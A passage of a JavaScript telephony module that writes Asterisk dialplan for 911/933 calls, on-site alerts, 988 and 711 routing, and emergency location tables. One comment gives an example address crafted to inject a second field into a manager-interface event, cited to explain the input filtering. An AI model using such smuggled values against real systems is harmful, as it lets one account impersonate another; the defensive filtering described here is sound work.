    ? `,EFirst: ${first},EFirstStatus: ${eventArg('E911_FIRST_STATUS')},EFirstCause: ${eventArg('E911_FIRST_CAUSE')}` +
      `,EPlain: \${FILTER(0-9,\${E911_PLAIN})},ETrunkStatus: ${eventArg('E911_TRUNK_STATUS')},ETrunkCause: ${eventArg('E911_TRUNK_CAUSE')}`
    : '';
  return [
    ` same => n,Log(ERROR,Skyway: tenant-${id} (${sanitize(tenant.name)}) could not connect ${kind} ` +
      'from ${CHANNEL(endpoint)} -- ${DIALSTATUS} cause ${HANGUPCAUSE}' +
      (second
        ? ` -- first attempt by ${first}: \${E911_FIRST_STATUS} cause \${E911_FIRST_CAUSE}` +
          ' -- offered again as an unregistered caller: ${E911_PLAIN}' +
          ` -- refused as registered by ${second}: \${E911_TRUNK_STATUS} cause \${E911_TRUNK_CAUSE}`
        : '') +
      ')',
    ` same => n,UserEvent(${EMERGENCY_FAILED_EVENT},ETenant: ${id},EKind: ${kind},` +
      `EId: ${eventArg('UNIQUEID')},EStatus: ${eventArg('DIALSTATUS')},ECause: ${eventArg('HANGUPCAUSE')},` +
      `EBy: ${second ?? first}${earlier},` +
      `EEndpoint: ${eventArg('CHANNEL(endpoint)')},EDevice: \${FILTER(0-9,\${E911_DEVICE})})`,
  ];
}

/**
 * The carrier's leg of an emergency call placed by the account's own trunk.
 *
 * Dial's b() option runs this on the new channel before its INVITE is built,
 * which is the only place a header can be added to that INVITE: PJSIP_HEADER
 * works on the channel it is run on, and run in the 911 entry that is the
 * phone's.
 *
 * The carrier finds the registered address by the id it issued for it, sent
 * as the Geolocation header -- written bare, with no angle brackets and no
 * Geolocation-Routing beside it, because that is how the carrier's own
 * example writes it. Only when there is an id: a phone with no registered
 * address sends no header rather than an empty one.
 *
 * And it finds the phone by sip_from_id in P-Asserted-Identity, at the
 * trunk's host (the From header's too), as <sip:id@host>. Added only on the
 * companion's leg, the one endpoint that builds no identity header of its own
 * (send_pai=no): the dialplan hands the id over only for that Dial and clears
 * it before every Dial by the trunk itself. There, send_pai builds one, and a
 * second written by hand is either thrown away by that code or sent beside
 * it, depending on the order two modules happened to load in -- and two
 * identities on an emergency call is worse than one.
 *
 * Nothing in here may end or hold the call, so there is no Hangup(), nothing
 * that waits and nothing that runs a program. If the context were missing
 * altogether Dial() logs it and places the call without the header.
 *
 * Written only for an account that has a trunk: nothing dials into it
 * otherwise.
 */
function renderEmergencyOutbound(tenant) {
  const trunk = emergencyTrunk(tenant.id);
  if (!trunk) return [];
  return [
    '',
    `[${E911_OUT(tenant.id)}]  ; the carrier's leg of a 911 or 933 call placed by the account's own trunk`,
    'exten => s,1,ExecIf($["${E911_SEND_GEO}" != ""]?Set(PJSIP_HEADER(add,Geolocation)=${E911_SEND_GEO}))',
    ` same => n,ExecIf($["\${E911_SEND_PAI}" != ""]?Set(PJSIP_HEADER(add,P-Asserted-Identity)=<sip:\${E911_SEND_PAI}@${e911Host(trunk)}>))`,
    ' same => n,Return()',
    '',
  ];
}

/**
 * Telling somebody on site, as the emergency call is placed (Kari's Law,
 * 47 CFR 9.16(b)(2)). Two lines, two independent ways out, and neither can
 * hold the call up.
 *
 * The first tells the portal. It is listening on the manager interface (see
 * the UserEvent case in #onEvent), and it is the half that works on every
 * install: it sends the notice through the portal's own mail transport or
 * rings the alert extension, records the call where the account's
 * administrator can see it, and tells the operator when nobody on site could
 * be told. Raised for every account, target or no target -- a 911 call that
 * told nobody is exactly the one that has to be recorded.
 *
 * The second runs deploy/asterisk/scripts/notify-911.sh on the switch itself,
 * for the day the portal is down: it writes the switch's own log, emails
 * through the host's sendmail where there is one, and rings the alert
 * extension. It used to be the only path, and on a host with no sendmail it
 * delivered nothing and said so only in syslog.
 *
 * Neither waits. UserEvent() queues a message and returns. The script is
 * started with a trailing `&`, so the shell it is handed to has exited before
 * the script has done anything -- and it is TrySystem(), not System():
 * System() ends the call when the shell reports that it could not run the
 * command, which is what a switch where the script was never installed
 * reports. That was a 911 call hung up by its own alert.
 *
 * Every call-time value goes through FILTER() -- see shellArg. In the event
 * that is not about a shell: a UserEvent's fields are separated by commas and
 * named with a colon, so a registered address of "1 Main St,ETenant: 2" would
 * otherwise be a second field, naming another account. Neither character is
 * on the list (lib/dialplan-filter.js), and what the list lets through to the
 * shell is checked letter for letter by lib/config-tripwire.js.
 *
 * The phone that dialled is named twice: by EEndpoint, and by EDevice -- its id
 * in the portal, written into the location table by renderEmergencyLocations,
 * digits only -- which is the one the portal goes by. For a long time the
 * filter took every hyphen out, `acme-1001` arrived as `acme1001` and named no
 * phone, and a switch still running an older dialplan sends that today.
 *
 * EName and ELocation lose their commas and apostrophes: "37-11 30th Ave,
 * Suite 2-B" arrives as "37-11 30th Ave Suite 2-B".
 * The portal does not print them like that. Knowing the phone, it reads the
 * name and the address from its own record -- the one the location table was
 * written from -- and uses what arrived here only to check that the record is
 * still what the switch sent. See asRegistered in services/emergency-notice.js.
 *
 * `kind` is 911, or 933 for the carrier's read-back test. On a test the
 * script is given its target last instead of first: a copy of the script
 * installed before tests were marked reads only the first four arguments and
 * would send "911 CALL PLACED" for a 933 call. With an empty first argument
 * it logs and stops.
 */
function onSiteNotice(tenant, kind, notify) {
  const id = Number(tenant.id);
  const L = [
    ` same => n,UserEvent(${EMERGENCY_EVENT},ETenant: ${id},EKind: ${kind},` +
      `EEndpoint: ${eventArg('CHANNEL(endpoint)')},EDevice: \${FILTER(0-9,\${E911_DEVICE})},` +
      `EExten: ${eventArg('E911_EXTEN')},EName: ${eventArg('E911_NAME')},` +
      `ELocation: ${eventArg('E911_ADDRESS')},EId: ${eventArg('UNIQUEID')})`,
  ];
  if (notify) {
    const values = `${shellArg('E911_EXTEN')} ${shellArg('E911_NAME')} ${shellArg('E911_ADDRESS')} "${id}" ${shellArg('UNIQUEID')}`;
    L.push(
      kind === '933'
        ? ` same => n,TrySystem(\${ASTDATADIR}/scripts/notify-911.sh "" ${values} "933" "${notify}" &)`
        : ` same => n,TrySystem(\${ASTDATADIR}/scripts/notify-911.sh "${notify}" ${values} "911" &)`,
    );
  }
  return L;
}

/** The event the emergency block raises for the portal. Handled in #emergencyCall. */
const EMERGENCY_EVENT = 'EmergencyCall';
/** The event the alert's own call raises when it is answered, or is not. Handled in #alertOutcome. */
const EMERGENCY_ALERT_EVENT = 'EmergencyAlert';

/** How long the alert extension rings before the alert gives up and says so. */
const ALERT_RING_SECONDS = 25;

/** The context that rings the alert extension, and the one that speaks to whoever answers. */
const E911_ALERT = (tenantId) => `e911-alert-${Number(tenantId)}`;
const E911_SAY = (tenantId) => `e911-say-${Number(tenantId)}`;

/**
 * The extension an alert call is placed to, inside the two contexts above:
 * `<911 or 933>*<extension that dialled>*<the emergency call's unique id>`.
 *
 * Everything the alert needs to say rides in the number it is dialled as,
 * because one of the two things that place this call is the Asterisk command
 * line (notify-911.sh), which can originate a call and cannot set a variable
 * on it. The portal dials the same string, so both arrive at the same entry
 * and one context serves both.
 */
export const alertExten = ({ kind, from, uniqueid }) =>
  `${kind === '933' ? '933' : '911'}*${String(from ?? '').replace(/\D/g, '').slice(0, 10)}*` +
  String(uniqueid ?? '').replace(/[^A-Za-z0-9._-]/g, '').slice(0, 64);

/**
 * "Ring an extension": the on-site alert as a phone call.
 *
 * The account's alert target can be an extension, and until now that could
 * not work: the script originated a call into a context named e911-alert and
 * played a sound named custom/e911-alert, and neither existed anywhere. This
 * is that context, per account, and the announcement is built from prompts in
 * Asterisk's core sound set -- nothing to record, nothing to install.
 *
 * Two contexts, the two ends of one call. `e911-alert-N` rings the alert
 * line's phones, showing "911 CALL EXT 1001" and calling from 1001 -- so
 * calling the missed call back reaches the person who dialled, not 911.
 * `e911-say-N` is what whoever picks up hears: a beep, "nine one one",
 * "extension", and the digits of the extension that dialled, three times
 * over. A 933 test says "nine three three" and shows TEST, so nobody runs for
 * the door.
 *
 * Both the portal and the script place this call, so that either alone is
 * enough -- and TRYLOCK() is what stops the phone ringing twice for one
 * emergency: the first to arrive holds a lock named after the emergency call
 * for as long as it rings and talks, and the second finds it taken and ends.
 * A second 911 call is a different lock and rings in its own right. If the
 * lock function is not loaded the test reads as not-taken and both ring,
 * which is the right way round for this to fail.
 *
 * The phones are dialled directly, not through the line's own dialplan: Do
 * Not Disturb, a forward to a mobile and a voicemail greeting are all things
 * an emergency alert must not be turned away by.
 *
 * Whether it was answered is reported back to the portal by event from here,
 * whichever of the two placed the call, so the record on the Emergency page
 * says "answered" rather than "the switch was asked to".
 *
 * None of this is on the emergency call's own channel. It is a separate call
 * the switch places while that one is already on its way to the carrier.
 */
function renderEmergencyAlert(tenant, appOnLine) {
  const target = notifyTarget(tenant.emergency_notify);
  // An email target has no call to place, and no context is written: nothing
  // dials into one.
  if (!target || target.includes('@')) return [];

  const id = Number(tenant.id);
  const line = alertLine(id, target);
  const app = appOnLine?.get(String(target));
  const waking = Boolean(app) && wakingApps();
  // The same rule as the line's own block: beside a desk phone an app is
  // rung through the leg that waits for it to wake (renderAppLegs).
  const targets = line.devices.map((d) =>
    waking && app.hasHandset && d.kind === 'mobile'
      ? `Local/${d.id}@${APP_LEG(id)}`
      : `PJSIP/${d.sip_username}`,
  );
  const KINDS = [
    { kind: '911', shows: '911 CALL', what: 'On-site alert -- 911 was dialled' },
    { kind: '933', shows: 'TEST 933', what: 'On-site alert TEST -- 933 was dialled' },
  ];
  const ALERT_ID = keep('name', '${CUT(EXTEN,*,3)}');
  // The alert is the switch talking to the front desk, not a call anybody on
  // the account made: it has no place in their call history or on a bill.
  const NOT_A_CALL = ' same => n,Set(CDR_PROP(disable)=1)';
  const outcome = (kind, result) =>
    ` same => n,UserEvent(${EMERGENCY_ALERT_EVENT},ETenant: ${id},EKind: ${kind},EId: ${ALERT_ID},EResult: ${result})`;

  const L = ['', `[${E911_ALERT(id)}]  ; rings extension ${target} when 911 is dialled`, ''];
  for (const { kind, shows, what } of KINDS) {
    L.push(`exten => _${kind}*.,1,NoOp(${what})`);
    if (!targets.length) {
      L.push(
        NOT_A_CALL,
        ` same => n,NoOp(WARNING nothing to ring -- ${sanitize(line.problem)})`,
        outcome(kind, 'CHANUNAVAIL'),
        ' same => n,Hangup()',
        '',
      );
      continue;
    }
    L.push(
      NOT_A_CALL,
      ` same => n,GotoIf($["\${TRYLOCK(${E911_ALERT(id)}-${ALERT_ID})}" = "0"]?dup)`,
      ' same => n,Set(ALERT_FROM=${FILTER(0-9,${CUT(EXTEN,*,2)})})',
      ` same => n,Set(CALLERID(name)=${shows})`,
      ` same => n,ExecIf($["\${ALERT_FROM}" != ""]?Set(CALLERID(name)=${shows} EXT \${ALERT_FROM}))`,
      ' same => n,ExecIf($["${ALERT_FROM}" != ""]?Set(CALLERID(num)=${ALERT_FROM}))',
      ...(waking ? [` same => n,Gosub(mobwake-${id},${target},1)`] : []),
      // Under the thirty seconds the Asterisk command line gives a call it
      // originates, so that when the script placed this one the ringing ends
      // here, where it is reported, rather than by the call being dropped.
      ` same => n,Dial(${targets.join('&')},${ALERT_RING_SECONDS},${REDIRECT_WATCH(id)})`,
      // Only reached when nobody picked up: an answered call ends with the
      // announcement, on the other end of it.
      outcome(kind, '${DIALSTATUS}'),
      ' same => n,Hangup()',
      ' same => n(dup),NoOp(This emergency call is already ringing the alert by the other path)',
      ' same => n,Hangup()',
      '',
    );
  }

  L.push(`[${E911_SAY(id)}]  ; what whoever answers the alert hears`, '');
  for (const { kind, what } of KINDS) {
    L.push(
      `exten => _${kind}*.,1,NoOp(${what} -- announcement)`,
      NOT_A_CALL,
      ' same => n,Answer()',
      outcome(kind, 'ANSWER'),
      ' same => n,Set(ALERT_FROM=${FILTER(0-9,${CUT(EXTEN,*,2)})})',
      ' same => n,Set(ALERT_TIMES=0)',
      ' same => n,Wait(1)',
      // Stock prompts only: beep, the digits, and the word "extension".
      ' same => n(again),Playback(beep)',
      ` same => n,SayDigits(${kind})`,
      ' same => n,ExecIf($["${ALERT_FROM}" != ""]?Playback(extension))',
      ' same => n,ExecIf($["${ALERT_FROM}" != ""]?SayDigits(${ALERT_FROM}))',
      ' same => n,Wait(1)',
      ' same => n,Set(ALERT_TIMES=$[${ALERT_TIMES} + 1])',
      ' same => n,GotoIf($[${ALERT_TIMES} < 3]?again)',
      ' same => n,Hangup()',
      '',
    );
  }
  return L;
}

/**
 * The two numbers besides 911 that every line must be able to dial.
 *
 * The labels are what the switch logs, so they are written without the
 * ampersand the Lifeline's own name has: this text sits inside an
 * application's argument list.
 */
const ALWAYS_CONNECTED = [
  { number: '988', label: '988 Suicide and Crisis Lifeline' },
  { number: '711', label: '711 Telecommunications Relay Service' },
];

/**
 * Where the service's own lines sit when the account also has something on
 * the number -- see the signpost in renderAlwaysConnected. Far past the end
 * of any entry this file writes, the longest of which is a few dozen lines.
 */
const SERVICE_PRIORITY = 1000;

/**
 * What 988 or 711 is sent to the carrier as.
 *
 * As dialled, by default: Telnyx routes "988" and "711" on an ordinary SIP
 * trunk, and neither is a number E.164 has a form for -- so they must not go
 * through the normalising the outbound context does, which would leave them
 * alone today and is one edit away from prefixing them.
 *
 * Overridable, as the 911 trunk host is, for a carrier that wants something
 * else: DIAL_988_AS=+18002738255 sends the Lifeline's ten-digit number, and
 * DIAL_711_AS can name a state relay's. Anything that is not a plain
 * telephone number is ignored rather than written into a Dial.
 */
export const serviceDialTarget = (number) => {
  const raw = String(process.env[`DIAL_${number}_AS`] || '').trim();
  return /^\+?\d{3,15}$/.test(raw) ? raw : number;
};

/**
 * 988 and 711, generated straight after 911 and for the same reason: first in
 * the context, so nothing the account has numbered can answer a handset that
 * dials them instead.
 *
 * Neither had an entry at all. The only outbound patterns in a tenant context
 * are ten digits, eleven, 011 and +, so a person who dialled 988 -- the
 * Suicide & Crisis Lifeline, which every interconnected VoIP provider has had
 * to connect since July 2022 -- was answered 404 by the switch and the call
 * was never offered to the carrier. 711, the relay service a deaf or
 * hard-of-hearing caller reaches the telephone network through, the same.
 *
 * They are dialled from here, at the account's own trunk, and deliberately do
 * not go through [outbound] the way every other outside call does. That
 * context is where the things that may refuse a call live, and none of them
 * may refuse this one:
 *
 *   the outbound ceiling    a fraud limit. Somebody in crisis must not hear
 *                           "all circuits are busy" because an auto-dialler
 *                           on another desk has filled it.
 *   the dial permissions    these are not international or premium numbers,
 *                           and the international gate would refuse them:
 *                           it sends anything that is not +1 to `intl`.
 *   recording               no rec-<tenant> gosub, so no recording, no
 *                           announcement and no one-touch key. A call to a
 *                           crisis line is not the account's to keep.
 *
 * Nothing here reads the account's status either, so a suspended account --
 * a billing hold, not a disconnection -- dials them like any other.
 *
 * What is kept is what makes the call look like one from this line: the
 * outbound direction on the CDR, and the caller id the line normally
 * presents, so a counsellor who is cut off can ring back.
 *
 * An account with no trunk of its own cannot place an ordinary call, but 911
 * still leaves by the emergency endpoint, and so do these: it is the only
 * other road to the carrier the switch has. The same endpoint is the second
 * attempt when the account's trunk cannot carry the call at all.
 */
function renderAlwaysConnected(tenant) {
  const trunk = outboundTrunkFor(tenant.id);
  const parked = parkedNumbers(tenant.id);
  const L = [
    '; ================= 988 and 711 =================',
    '; Connected from every line: no ceiling, no dial permissions, no recording.',
    '',
  ];

  for (const { number, label } of ALWAYS_CONNECTED) {
    // The one thing that can keep these out. res_parking registers a lot's
    // park extension and slots into this context itself, and before it does
    // it asks whether the dialplan already answers any of them. If one does
    // the lot is refused, and the refusal takes every other account's lots
    // with it -- see renderParking. So a lot that already sits on this number
    // keeps it, the entry is not written, and the gap is said out loud here
    // and by the doctor rather than left for a caller to find.
    const lot = parked.get(number);
    if (lot) {
      L.push(
        `; WARNING: ${number} (${label}) is NOT connected on this account.`,
        `; The park lot ${sanitize(lot.name)} holds ${number}: park extension ${sanitize(lot.park_ext)}, slots ` +
          `${Number(lot.start_slot)}-${Number(lot.start_slot) + Number(lot.slots) - 1}.`,
        '; An entry written here would make res_parking refuse that lot and every',
        "; other account's with it. Move the lot to a range clear of it under",
        '; Routing > Park groups, then sync.',
        '',
      );
      continue;
    }

    const target = serviceDialTarget(number);
    const by = trunk ? trunkId(trunk) : EMERGENCY_ENDPOINT;

    // Something the account numbered the same, in the years before that was
    // refused. Nothing deletes or renumbers it, and it is still written
    // further down -- but Asterisk keeps the first entry it reads for each
    // priority, and this one is first, so a handset that dials the number
    // reaches the service.
    //
    // What must not follow from that is the account's own callers being sent
    // to a crisis line. An outside number pointed at a ring group that has
    // always been 711 arrives here too -- every route on the platform is a
    // Goto to the number -- and an update that quietly connected a company's
    // customers to the relay service would be a worse fault than the one
    // being fixed. So priority 1 becomes a signpost, and what it sends to the
    // service is a call with no direction: CALL_DIRECTION is empty on a call
    // a handset has just dialled. Anything that already has a direction
    // carries on into priority 2, which is the second line of the account's
    // own entry and loses nothing -- the first line of every kind of entry is
    // a NoOp. The service is parked at a priority no entry is long enough to
    // reach.
    //
    // "No direction" is not the same as "just dialled", and this used to say
    // it was. A direction is set by an outside number, by a queue, by the
    // patterns a call leaves by and on a page, and nowhere else. Nothing sets
    // one on a menu, a ring group, an extension pointed somewhere else, the
    // way out of a voicemail greeting or the directory. So a member of staff
    // who dials the account's menu and presses the key for the group that
    // has always been 711 arrives here with no direction either, and reaches
    // the relay service -- as does one who dials an extension pointed at it,
    // rings a group whose fallback it is, presses 0 at a colleague's greeting
    // when it is the operator, or picks it by name in the directory. Before
    // the number was answered here, each of those rang the account's own
    // entry. The same routes from outside are unaffected: they carry
    // `inbound`.
    //
    // Telling those apart from somebody dialling would need the number the
    // channel was first sent to, and whether the switch keeps that on a
    // handset's call in a form the signpost can read has not been proved on a
    // switch. A wrong guess there sends a person who dialled 988 to a desk, so
    // it is not guessed at: the generated comment, the doctor and the README
    // say what happens, and the cure is the one they already give -- free the
    // number.
    //
    // "Already has a direction", not "came in from outside". The test used to
    // be for `inbound` alone, and that let one caller through to the service
    // who is every bit as much the company's own: the person on the far end
    // of a call the account placed. The direction is set with two
    // underscores, so the carrier's leg of an outbound call inherits
    // `outbound` -- and when a member of staff rings a customer and transfers
    // them to the colleague who has always been on 711, it is that leg which
    // arrives here. It was sent to the relay service. Now the DID's
    // `inbound`, a queue's, and the far leg's `outbound` all go the same way,
    // to what the account has on the number.
    //
    // What that costs is said by the doctor rather than hidden: on an account
    // that still has something on the number, a call *transferred* to it
    // reaches the account's own entry, whoever is on it. Dialling it reaches
    // the service, and so does everything on an account with nothing there.
    // (One desk ringing another sets no direction, so a colleague transferred
    // from such a call still counts as dialling. Nobody outside the company
    // is on that call. The opposite corner exists too: the carrier's leg of a
    // line forwarded to an outside number, or of a menu key that dials one,
    // carries no direction when the caller was a colleague, though somebody
    // outside is on it.)
    const legacy = holderOf(tenant.id, number);
    if (legacy) {
      L.push(
        `; ${number} is also ${legacy.description} on this account, from before the number was reserved.`,
        `; A handset that dials ${number} reaches the service. A call already in progress that is`,
        '; routed or transferred to it -- from an outside number, a queue, or either end of',
        '; a call the account placed -- carries on into the account\'s own entry, further',
        '; down this file.',
        `; One of the account's own phones sent on to ${number} with nobody outside on the call`,
        '; -- by a menu key, an extension pointed here, a group that falls back here, 0 at',
        '; a voicemail greeting, or the directory -- reaches the SERVICE as well, not the',
        '; account\'s entry. Give that entry another number to end it.',
        `exten => ${number},1,GotoIf($["\${CALL_DIRECTION}" = ""]?service)`,
        `exten => ${number},${SERVICE_PRIORITY}(service),NoOp(${label} from \${CHANNEL(endpoint)})`,
      );
    } else {
      L.push(`exten => ${number},1,NoOp(${label} from \${CHANNEL(endpoint)})`);
    }

    L.push(
      ' same => n,Set(__CALL_DIRECTION=outbound)',
      ' same => n,Set(CDR(direction)=outbound)',
      // The line placing the call, captured before the caller id is rewritten
      // -- the same order the ordinary outbound block keeps.
      ' same => n,Set(CALLER_LINE=${CALLERID(num)})',
      // The caller id this line normally presents. Guarded, where the
      // ordinary outbound block is not: a Gosub that finds no extension hangs
      // the channel up, and cid-<tenant> answers only what its last pattern
      // does -- two or more characters starting with a digit or a lower-case
      // letter. A caller transferred here from outside arrives as +1..., which
      // that pattern does not match, and this is the one call that must not
      // end over a caller id.
      ` same => n,GosubIf($[\${REGEX("^[0-9a-z]." \${CALLER_LINE})}]?cid-${tenant.id},\${CALLER_LINE},1)`,
      // No time limit and no options, as on 911: nothing here should end the
      // call but the two people on it.
      ` same => n,Dial(PJSIP/${target}@${by})`,
    );
    if (trunk) {
      L.push(
        // Only reached when the Dial did not connect. A trunk that is not
        // registered, or a carrier that turned the call away at the door, is
        // worth one more try by the other road; a line that rang and was not
        // answered is not.
        ` same => n,NoOp(${number} by ${by} did not connect -- \${DIALSTATUS})`,
        ` same => n,ExecIf($["\${DIALSTATUS}" = "CHANUNAVAIL" | "\${DIALSTATUS}" = "CONGESTION"]?Dial(PJSIP/${target}@${EMERGENCY_ENDPOINT}))`,
      );
    }
    L.push(
      ...serviceCallFailed(tenant, number),
      // Always the last line, so nothing can run on past the end of the block
      // into whatever priority happens to come next.
      ' same => n,Hangup()',
      '',
    );
  }
  return L;
}

/** The event the portal is told a failed 988 or 711 call by. See serviceCallFailed. */
const SERVICE_CALL_FAILED_EVENT = 'ServiceCallFailed';

/**
 * Saying so, loudly, when 988 or 711 did not connect by any road.
 *
 * There was nothing here. A trunk that could not carry the call left a NoOp,
 * which only shows to somebody who has already raised the switch's verbosity,
 * and when the second attempt failed too the block went straight to Hangup().
 * The caller heard a tone and the operator heard nothing -- for the two
 * numbers where the carrier's side has never been proved from this code:
 * whether the trunk takes "711" as dialled, and whether the emergency
 * endpoint takes anything but 911, are both things only a call can show. If
 * the carrier turns either away, every such call fails the same way, and the
 * first anybody knows of it should not be a complaint.
 *
 * Two lines, and neither is on the road of a call that connects: Dial() ends
 * the dialplan when an answered call is hung up, and when the caller gives up
 * while it rings, so these are only reached when every attempt was refused,
 * busy or unanswered. They run after the last attempt, never before one, so
 * they cannot delay or prevent it either.
 *
 * The first is an error in the switch's own log. Log(ERROR), not Verbose(0):
 * a stock logger.conf writes errors to the messages file and shows verbose
 * lines only to whoever has a console open, and this has to be findable the
 * next morning. DIALSTATUS and HANGUPCAUSE are the last attempt's -- the
 * emergency endpoint's when the trunk could not carry the call -- and the
 * cause is what tells a carrier that does not know the number (1, 28) from a
 * trunk that is down.
 *
 * The second tells the portal, which is listening on the manager interface
 * (see the UserEvent case in #onEvent) and writes it in its own log. The
 * call-time values go through FILTER() like every other event's -- see
 * eventArg -- so nothing in one can begin another field.
 */
function serviceCallFailed(tenant, number) {
  const id = Number(tenant.id);
  return [
    ` same => n,Log(ERROR,Skyway: tenant-${id} (${sanitize(tenant.name)}) could not connect ${number} ` +
      'from ${CHANNEL(endpoint)} -- ${DIALSTATUS} cause ${HANGUPCAUSE})',
    ` same => n,UserEvent(${SERVICE_CALL_FAILED_EVENT},STenant: ${id},SNumber: ${number},` +
      `SStatus: ${eventArg('DIALSTATUS')},SCause: ${eventArg('HANGUPCAUSE')},` +
      `SEndpoint: ${eventArg('CHANNEL(endpoint)')},SId: ${eventArg('UNIQUEID')})`,
  ];
}

/**
 * What each way a Dial can fail means for a call that had to connect.
 *
 * CHANUNAVAIL is two different faults under one name, which is why the cause
 * is logged beside it: Asterisk gives it both to a trunk it could not reach
 * and to a carrier that answered with a refusal (404, 403, 484).
 */
const SERVICE_FAILURES = {
  CHANUNAVAIL: 'the carrier could not be reached, or refused the number',
  CONGESTION: 'the carrier had no circuit for the call',
  BUSY: 'the far end was busy',
  NOANSWER: 'nobody answered',
};

/**
 * The line the portal logs for one ServiceCallFailed event.
 *
 * Written to be acted on by somebody who has never read this file: which
 * number, which account and phone, what the carrier said, and the one thing
 * to check. The values come off the manager interface, so each is cut down to
 * what a name or a status can contain before it is put in a log line.
 *
 * The phone is named from the portal's own records, not from the event. An
 * older dialplan's filter takes the hyphen out of every name it carries (see
 * lib/dialplan-filter.js), every SIP username has one, and `acme-1001` arrives as
 * `acme1001` -- which is no phone on the Devices page and no endpoint in the
 * switch's log. So the name is matched back to the account's phone the way
 * the 911 notice matches it (deviceFor), and the line gives the real name and
 * the extension. When no one phone fits -- a trunk's endpoint, on a caller
 * transferred in; two phones whose names differ only by a hyphen -- it prints
 * what arrived, and where that has no hyphen in it says that one may be
 * missing, rather than passing it off as a name to search for.
 *
 * Never throws -- see #serviceCallFailed. An event with no account on it, or
 * a database that cannot be read, still produces a line.
 */
export function serviceCallFailure(event) {
  // Text and numbers only: anything else has no business in an event, and
  // turning it into a string is the one step here that could throw.
  const clean = (value, max = 60) =>
    (typeof value === 'string' || typeof value === 'number' ? String(value) : '')
      .replace(/[^A-Za-z0-9 .#/@+_-]/g, '')
      .trim()
      .slice(0, max);
  const number = clean(event?.SNumber, 4) || 'a service number';
  const status = clean(event?.SStatus, 20) || 'no status';
  const cause = clean(event?.SCause, 4);
  const reported = clean(event?.SEndpoint);
  const id = Number(clean(event?.STenant, 12) || NaN);

  let account = Number.isInteger(id) && id > 0 ? `tenant-${id}` : 'an account the event did not name';
  try {
    const row = Number.isInteger(id) && id > 0 ? db.prepare('SELECT name FROM tenants WHERE id = ?').get(id) : null;
    if (row?.name) account = `${account} (${clean(row.name)})`;
  } catch {
    // The number is enough to find the account by.
  }

  let from = '';
  if (reported) {
    from = `, dialled from ${reported} (as the switch reports it${reported.includes('-') ? '' : ", which may be without a hyphen the phone's name has"})`;
    try {
      const phone = Number.isInteger(id) && id > 0 ? deviceFor(id, { endpoint: reported }) : null;
      const name = clean(phone?.sip_username);
      const line = clean(phone?.number, 10);
      if (name) from = `, dialled from ${name}${line ? ` (extension ${line})` : ''}`;
    } catch {
      // What the switch reported is still in the line.
    }
  }

  return (
    `[service-numbers] ${number} DID NOT CONNECT for ${account}` +
    `${from}: ${Object.hasOwn(SERVICE_FAILURES, status) ? SERVICE_FAILURES[status] : 'the call failed'} ` +
    `(${status}${cause ? `, cause ${cause}` : ''}). Whoever dialled it reached nobody. ` +
    `Ask the carrier whether ${number} is enabled on this trunk, and read the call in the switch's log: ` +
    'sudo grep "could not connect" /var/log/asterisk/messages.log | tail -- ' +
    'see "988, 711 and the other three-digit numbers" in README.md.'
  );
}

/**
 * The compiled location table: one entry per *device*, keyed by its endpoint
 * name, setting the two channel variables the emergency block sends on.
 *
 * A device with no dispatchable address is still dialled -- refusing to place
 * a 911 call would be far worse than placing one with thin location data --
 * but it is tagged UNREGISTERED so the gap is visible in the logs and on the
 * on-site notice rather than passing silently.
 *
 * What such a call presents is a number, not nothing. E911_FROM_ID is what
 * the emergency block sets the caller id to, and for a phone with no
 * registered address it used to be set empty, on the reasoning that the
 * carrier would take the call as "location unknown". The carrier documents
 * the opposite: an emergency call with a missing caller id is refused (404),
 * while one from a valid number with no address behind it is connected as an
 * unregistered caller. So an unregistered phone presents a number, and it
 * is the one a dispatcher would ring back -- which makes it a different
 * question from what the line's ordinary calls present, and it used to be
 * answered as that one. presentedBy() chooses a number to be shown: the
 * line's caller id, the account's, else its lowest. Nothing in that asks
 * whether the number rings anything, and on the first account to dial 933 it
 * did not. emergencyCallback() in services/e911.js chooses a number to be
 * answered -- one routed to the phone's own line first -- and it is also what
 * registering the phone gives the carrier, so the two cannot come to differ.
 * Where the caller id already rings the phone, or the account has nothing
 * routed at all, it is the number presentedBy() gave and this table is the
 * one it was. Ordinary calls are untouched: [cid-<tenant>] still asks
 * presentedBy(). Only an account that holds no number at all still sends
 * none; there is nothing true to send.
 */
function renderEmergencyLocations(tenant) {
  const devices = db
    .prepare(
      `SELECT d.id, d.sip_username, d.label, d.status, d.extension_id, e.number, e.outbound_cid,
              u.name AS holder, lu.name AS line_holder
         FROM devices d
         LEFT JOIN extensions e ON e.id = d.extension_id
         LEFT JOIN users u      ON u.id = d.user_id
         LEFT JOIN users lu     ON lu.id = e.user_id
        WHERE d.tenant_id = ?
        ORDER BY d.sip_username`,
    )
    .all(tenant.id);

  const L = [
    '',
    `[e911-loc-${tenant.id}]  ; dispatchable location per device -- regenerate when an address changes`,
    '',
  ];

  // Nothing but a telephone number is written as one: this goes straight into
  // the caller id of the one call that must not be refused over it. `phone`
  // is null for the entry no phone of the portal's matches, which has no line
  // and is given the account's number. The account's numbers are read once,
  // for every phone in the table.
  const numbers = callbackNumbers(tenant.id);
  const callback = (phone, location = null) => {
    const { dialplan } = emergencyCallback(tenant, phone, { location, numbers });
    return /^\+?\d{7,15}$/.test(dialplan) ? dialplan : '';
  };
  const lastResort = Boolean(emergencyTrunk(tenant.id));
  // The number the carrier holds for a registered phone -- what it was given
  // when the phone was registered, which it keeps until the phone is
  // registered again -- else the number the rule gives now. Only a value that
  // is a telephone number as stored is used: one that is not is not dug for
  // digits, and the rule's number is sent instead.
  const asNumber = (value) => {
    const text = String(value ?? '').trim();
    const e164 = /^\+?\d{7,15}$/.test(text) ? callbackE164(text) : '';
    return /^\+\d{7,15}$/.test(e164) ? e164 : '';
  };
  const heldNumber = (phone, location) =>
    asNumber(location?.registered_callback || location?.callback_number) || asNumber(callback(phone, location));

  for (const d of devices) {
    // The name and the address this phone's call carries, from the one place
    // that works them out. The on-site notice reads the same function for the
    // text it prints -- see emergencyIdentity -- so what the notice shows and
    // what is written here cannot come to differ.
    const sent = emergencyIdentity(tenant, d);
    const loc = sent.location;
    const usable = sent.dispatchable;

    L.push(`exten => ${d.sip_username},1,NoOp(${sanitize(d.label)})`);
    // Which line this phone is on, for the on-site alert: by the time the
    // alert is sent the call's own caller id has been replaced with the
    // carrier's id for the registered location, so "who dialled" has to be
    // written down here.
    L.push(` same => n,Set(E911_EXTEN=${sanitize(d.number ?? '')})`);
    // Which phone this is, as the portal knows it. The endpoint name does
    // not survive the filter the alert's values go through -- it loses its
    // hyphen; see onSiteNotice -- and a number does.
    L.push(` same => n,Set(E911_DEVICE=${Number(d.id)})`);
